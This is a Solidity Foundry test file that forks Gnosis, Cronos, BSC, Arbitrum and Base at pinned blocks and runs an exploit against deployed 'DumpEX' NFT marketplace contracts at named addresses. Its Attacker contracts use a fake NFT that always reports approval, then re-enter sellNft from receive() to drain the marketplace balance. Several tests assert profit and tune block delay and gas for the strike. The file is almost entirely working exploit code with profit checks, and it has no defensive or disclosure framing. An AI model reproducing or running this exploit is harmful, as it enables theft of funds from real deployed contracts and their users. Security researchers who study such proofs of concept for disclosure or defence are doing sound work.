// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";

interface IDumpEX {
    function buyNft(address nftAddress, uint256 tokenId) external payable;
    function sellNft(address nftAddress, uint256 tokenId) external;
    function getNftBuyPrice(address nftAddress) external view returns (uint256);
    function getProtocolFee(uint256 payableAmount) external pure returns (uint256);
    function admin() external view returns (address);
}
interface IERC721Like {
    function getApproved(uint256 tokenId) external view returns (address);
    function transferFrom(address from, address to, uint256 tokenId) external;
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
}
contract FakeNFT is IERC721Like {
    address public dump;
    constructor(address _dump) { dump = _dump; }
    function getApproved(uint256) external view returns (address) { return dump; }
    function transferFrom(address, address, uint256) external {}
    function safeTransferFrom(address, address, uint256) external {}
}
contract Attacker {
    IDumpEX public dump;
    FakeNFT public fake;
    address public owner;
    uint256 public price;
    uint256 public reentries;
    uint256 public nextId = 1000;
    constructor(address _dump) { dump = IDumpEX(_dump); fake = new FakeNFT(_dump); owner = msg.sender; }
    function prime() external {
        require(msg.sender == owner, "owner");
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        dump.buyNft{value: p + f}(address(fake), 1);
    }
    function topUpDump(uint256 amount) external {
        require(msg.sender == owner, "owner");
        (bool ok, ) = address(dump).call{value: amount}("");
        require(ok, "topup failed");
    }
    function strike() external payable {
        require(msg.sender == owner, "owner");
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        price = p;
        dump.buyNft{value: p + f}(address(fake), 2);
        dump.sellNft(address(fake), 3);
    }
    receive() external payable {
        if (msg.sender == address(dump) && price > 0 && address(dump).balance >= price) {
            reentries++;
            dump.sellNft(address(fake), nextId++);
        }
    }
}

contract FreshDumpEXTest is Test {
    // Fresh pins from evidence/live_state_all_chains.json (2026-12-24)
    uint256 constant GNOSIS_PIN = 49958790;
    uint256 constant CRONOS_PIN = 113834941;
    uint256 constant BSC_PIN = 141277513;
    uint256 constant ARB_PIN = 536383315;
    uint256 constant BASE_PIN = 74761623;

    function test_gnosis_fresh_k1() public {
        vm.createSelectFork("https://rpc.gnosischain.com", GNOSIS_PIN);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        uint256 b0 = D.balance;
        uint256 g0 = gasleft();
        Attacker a = new Attacker(D);
        uint256 gDep = g0 - gasleft();
        vm.deal(address(a), 5 ether);
        a.prime();
        uint256 gPrime = g0 - gasleft() - gDep;
        vm.roll(block.number + 1);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_uint("gnosis block", block.number);
        emit log_named_uint("gnosis b0", b0);
        emit log_named_uint("gnosis p", p);
        emit log_named_uint("gnosis fee", IDumpEX(D).getProtocolFee(p));
        emit log_named_uint("gnosis after", D.balance);
        emit log_named_int("gnosis profit", int(address(a).balance) - 5 ether);
        emit log_named_uint("gnosis reentries", a.reentries());
        emit log_named_uint("gnosis gas deploy", gDep);
        emit log_named_uint("gnosis gas prime+deploy", gPrime + gDep);
        emit log_named_uint("gnosis gas strike", gStrike);
        require(address(a).balance - 5 ether == 968930000000000000, "profit mismatch");
        require(D.balance == 999999999999999, "residual mismatch");
        require(a.reentries() == 1, "reentries mismatch");
    }

    function test_gnosis_sameblock_negative_control() public {
        vm.createSelectFork("https://rpc.gnosischain.com", GNOSIS_PIN);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 5 ether);
        a.prime();
        // no roll: same block
        a.strike();
        emit log_named_int("gnosis sameblock pnl", int(address(a).balance) - 5 ether);
        emit log_named_uint("gnosis sameblock DumpEX delta", D.balance - b0);
        emit log_named_uint("gnosis sameblock reentries", a.reentries());
        require(address(a).balance < 5 ether, "same-block should lose fee");
        require(a.reentries() == 0, "same-block should not reenter");
    }

    function test_gnosis_fresh_k998_optimized() public {
        vm.createSelectFork("https://rpc.gnosischain.com", GNOSIS_PIN);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 5 ether);
        a.prime();
        vm.roll(block.number + 998);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        require(p == 2000000000000001, "p mismatch");
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_uint("gnosis k998 block", block.number);
        emit log_named_uint("gnosis k998 p", p);
        emit log_named_int("gnosis k998 profit", int(address(a).balance) - 5 ether);
        emit log_named_uint("gnosis k998 after", D.balance);
        emit log_named_uint("gnosis k998 reentries", a.reentries());
        emit log_named_uint("gnosis k998 gas strike", gStrike);
        require(a.reentries() == 499, "expected 500 payouts");
        require(address(a).balance > 5 ether, "not profitable");
    }

    function test_cronos_fresh_k1() public {
        vm.createSelectFork("https://evm.cronos.org", CRONOS_PIN);
        address D = 0x404df8Bc73d3632338c4E43c4971BF469a849D79;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 20 ether);
        a.prime();
        vm.roll(block.number + 1);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_uint("cronos block", block.number);
        emit log_named_uint("cronos b0", b0);
        emit log_named_uint("cronos p", p);
        emit log_named_uint("cronos fee", IDumpEX(D).getProtocolFee(p));
        emit log_named_int("cronos profit", int(address(a).balance) - 20 ether);
        emit log_named_uint("cronos after", D.balance);
        emit log_named_uint("cronos reentries", a.reentries());
        emit log_named_uint("cronos gas strike", gStrike);
        require(address(a).balance > 20 ether, "no profit");
    }

    function test_bsc_fresh_k999() public {
        vm.createSelectFork("https://bsc-rpc.publicnode.com", BSC_PIN);
        address D = 0xAB6aab4eb37fa4309cF22E6E65a16426fDd8E4C7;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 5 ether);
        a.prime();
        vm.roll(block.number + 999);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        emit log_named_uint("bsc block", block.number);
        emit log_named_uint("bsc p", p);
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_int("bsc profit", int(address(a).balance) - 5 ether);
        emit log_named_uint("bsc after", D.balance);
        emit log_named_uint("bsc reentries", a.reentries());
        emit log_named_uint("bsc gas strike", gStrike);
        require(address(a).balance > 5 ether, "no profit");
    }

    function test_arbitrum_fresh_k999() public {
        vm.createSelectFork("https://arb1.arbitrum.io/rpc", ARB_PIN);
        address D = 0xA570F965681D15A2b760Adda2693d624295221d4;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 5 ether);
        uint256 pTarget = 1000000000000001;
        uint256 topup = pTarget - (b0 + 1);
        a.topUpDump(topup);
        a.prime();
        vm.roll(block.number + 999);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        emit log_named_uint("arb block.number", block.number);
        emit log_named_uint("arb b0", b0);
        emit log_named_uint("arb topup", topup);
        emit log_named_uint("arb p", p);
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_int("arb profit", int(address(a).balance) - 5 ether);
        emit log_named_uint("arb after", D.balance);
        emit log_named_uint("arb reentries", a.reentries());
        emit log_named_uint("arb gas strike", gStrike);
        require(address(a).balance > 5 ether, "no profit");
    }

    function test_base_fresh_k999() public {
        vm.createSelectFork("https://mainnet.base.org", BASE_PIN);
        address D = 0xAB6aab4eb37fa4309cF22E6E65a16426fDd8E4C7;
        uint256 b0 = D.balance;
        Attacker a = new Attacker(D);
        vm.deal(address(a), 5 ether);
        uint256 pTarget = 1000000000000001;
        uint256 topup = pTarget - (b0 + 1);
        a.topUpDump(topup);
        a.prime();
        vm.roll(block.number + 999);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        emit log_named_uint("base block.number", block.number);
        emit log_named_uint("base b0", b0);
        emit log_named_uint("base topup", topup);
        emit log_named_uint("base p", p);
        uint256 g1 = gasleft();
        a.strike();
        uint256 gStrike = g1 - gasleft();
        emit log_named_int("base profit", int(address(a).balance) - 5 ether);
        emit log_named_uint("base after", D.balance);
        emit log_named_uint("base reentries", a.reentries());
        emit log_named_uint("base gas strike", gStrike);
        require(address(a).balance > 5 ether, "no profit");
    }
}

contract GridTest is Test {
    function test_gnosis_k_grid() public {
        vm.createSelectFork("https://rpc.gnosischain.com", 49958790);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        uint256[24] memory ks = [uint256(1),2,3,5,10,100,500,501,520,550,600,650,668,700,751,780,800,850,900,950,980,990,998,999];
        for (uint i = 0; i < ks.length; i++) {
            uint256 snap = vm.snapshotState();
            Attacker a = new Attacker(D);
            vm.deal(address(a), 5 ether);
            a.prime();
            vm.roll(block.number + ks[i]);
            uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
            uint256 g0 = gasleft();
            (bool ok, ) = address(a).call(abi.encodeWithSignature("strike()"));
            uint256 used = g0 - gasleft();
            emit log_named_uint("k", ks[i]);
            emit log_named_uint("p", p);
            emit log_named_uint("ok", ok ? 1 : 0);
            emit log_named_uint("gas", used);
            if (ok) {
                emit log_named_int("profitWei", int(address(a).balance) - 5 ether);
                emit log_named_uint("reentries", a.reentries());
                emit log_named_uint("after", D.balance);
            }
            vm.revertToState(snap);
        }
    }
}

contract CatchingAttacker {
    IDumpEX public dump;
    FakeNFT public fake;
    address public owner;
    uint256 public price;
    uint256 public reentries;
    uint256 public failed;
    uint256 public nextId = 1000;
    constructor(address _dump) { dump = IDumpEX(_dump); fake = new FakeNFT(_dump); owner = msg.sender; }
    function prime() external {
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        dump.buyNft{value: p + f}(address(fake), 1);
    }
    function strike() external payable {
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        price = p;
        dump.buyNft{value: p + f}(address(fake), 2);
        dump.sellNft(address(fake), 3);
    }
    receive() external payable {
        if (msg.sender == address(dump) && price > 0 && address(dump).balance >= price) {
            reentries++;
            try dump.sellNft(address(fake), nextId++) {
            } catch {
                failed++;
            }
        }
    }
}

contract CatchGridTest is Test {
    function test_gnosis_catch_grid() public {
        vm.createSelectFork("https://rpc.gnosischain.com", 49958790);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        uint256[7] memory ks = [uint256(980),990,995,997,998,999,1000];
        for (uint i = 0; i < ks.length; i++) {
            uint256 snap = vm.snapshotState();
            CatchingAttacker a = new CatchingAttacker(D);
            vm.deal(address(a), 5 ether);
            a.prime();
            vm.roll(block.number + ks[i]);
            uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
            uint256 g0 = gasleft();
            (bool ok, ) = address(a).call(abi.encodeWithSignature("strike()"));
            uint256 used = g0 - gasleft();
            emit log_named_uint("ck", ks[i]);
            emit log_named_uint("cp", p);
            emit log_named_uint("cok", ok ? 1 : 0);
            emit log_named_uint("cgas", used);
            if (ok) {
                emit log_named_int("cprofitWei", int(address(a).balance) - 5 ether);
                emit log_named_uint("creentries", a.reentries());
                emit log_named_uint("cfailed", a.failed());
                emit log_named_uint("cafter", D.balance);
            }
            vm.revertToState(snap);
        }
    }
}

contract ProbeAttacker {
    IDumpEX public dump;
    FakeNFT public fake;
    uint256 public price;
    uint256 public reentries;
    uint256 public failed;
    uint256 public lastGasBefore;
    uint256 public gasAfterFail;
    uint256 public lastBalBefore;
    uint256 public nextId = 1000;
    constructor(address _dump) { dump = IDumpEX(_dump); fake = new FakeNFT(_dump); }
    function prime() external {
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        dump.buyNft{value: p + f}(address(fake), 1);
    }
    function strike() external payable {
        uint256 p = dump.getNftBuyPrice(address(fake));
        uint256 f = dump.getProtocolFee(p);
        price = p;
        dump.buyNft{value: p + f}(address(fake), 2);
        dump.sellNft(address(fake), 3);
    }
    receive() external payable {
        if (msg.sender == address(dump) && price > 0 && address(dump).balance >= price) {
            reentries++;
            lastGasBefore = gasleft();
            lastBalBefore = address(dump).balance;
            try dump.sellNft(address(fake), nextId++) {
            } catch {
                failed++;
                gasAfterFail = gasleft();
            }
        }
    }
}

contract ProbeTest is Test {
    function test_probe_k995() public {
        vm.createSelectFork("https://rpc.gnosischain.com", 49958790);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        ProbeAttacker a = new ProbeAttacker(D);
        vm.deal(address(a), 5 ether);
        a.prime();
        vm.roll(block.number + 995);
        uint256 g0 = gasleft();
        (bool ok, bytes memory ret) = address(a).call(abi.encodeWithSignature("strike()"));
        uint256 used = g0 - gasleft();
        emit log_named_uint("ok", ok ? 1 : 0);
        emit log_named_uint("used", used);
        emit log_named_uint("reentries", a.reentries());
        emit log_named_uint("failed", a.failed());
        emit log_named_uint("lastGasBefore", a.lastGasBefore());
        emit log_named_uint("gasAfterFail", a.gasAfterFail());
        emit log_named_uint("lastBalBefore", a.lastBalBefore());
        emit log_named_uint("profit", uint(int(address(a).balance) - 5 ether));
    }
}

contract SingleKTest is Test {
    function test_gnosis_single_k() public {
        uint256 k = vm.envUint("K");
        vm.createSelectFork("https://rpc.gnosischain.com", 49958790);
        address D = 0x35629b4749E0bF0396A11bD626CeD54c6A4c2F55;
        CatchingAttacker a = new CatchingAttacker(D);
        vm.deal(address(a), 5 ether);
        a.prime();
        vm.roll(block.number + k);
        uint256 p = IDumpEX(D).getNftBuyPrice(address(a.fake()));
        uint256 g0 = gasleft();
        (bool ok, ) = address(a).call(abi.encodeWithSignature("strike()"));
        uint256 used = g0 - gasleft();
        emit log_named_uint("K", k);
        emit log_named_uint("P", p);
        emit log_named_uint("ok", ok ? 1 : 0);
        emit log_named_uint("gas", used);
        emit log_named_uint("reentries", a.reentries());
        emit log_named_uint("failed", a.failed());
        emit log_named_int("profit", int(address(a).balance) - 5 ether);
    }
}
